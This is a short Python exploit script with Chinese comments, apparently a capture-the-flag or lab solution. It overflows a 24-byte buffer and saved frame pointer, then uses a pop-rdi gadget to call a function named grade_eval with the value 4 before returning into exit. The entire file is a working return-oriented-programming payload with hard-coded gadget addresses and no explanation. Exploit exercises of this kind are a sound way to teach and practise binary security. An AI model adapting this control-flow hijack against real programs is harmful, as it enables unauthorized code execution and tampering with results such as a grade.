import struct
import sys

POP_RDI_RET = 0x401A33
GRADE_EVAL = 0x401978
EXIT_PLT = 0x4016E0


def p64(value):
    return struct.pack("<Q", value)


payload = b"B" * 24             # expression + saved rbp
payload += p64(POP_RDI_RET)     # rdi <- 下一个槽位
payload += p64(4)               # grade = 4
payload += p64(GRADE_EVAL)      # 调用 grade_eval
payload += p64(EXIT_PLT)        # 返回后跳 exit@plt
payload += b"\n"

sys.stdout.buffer.write(payload)
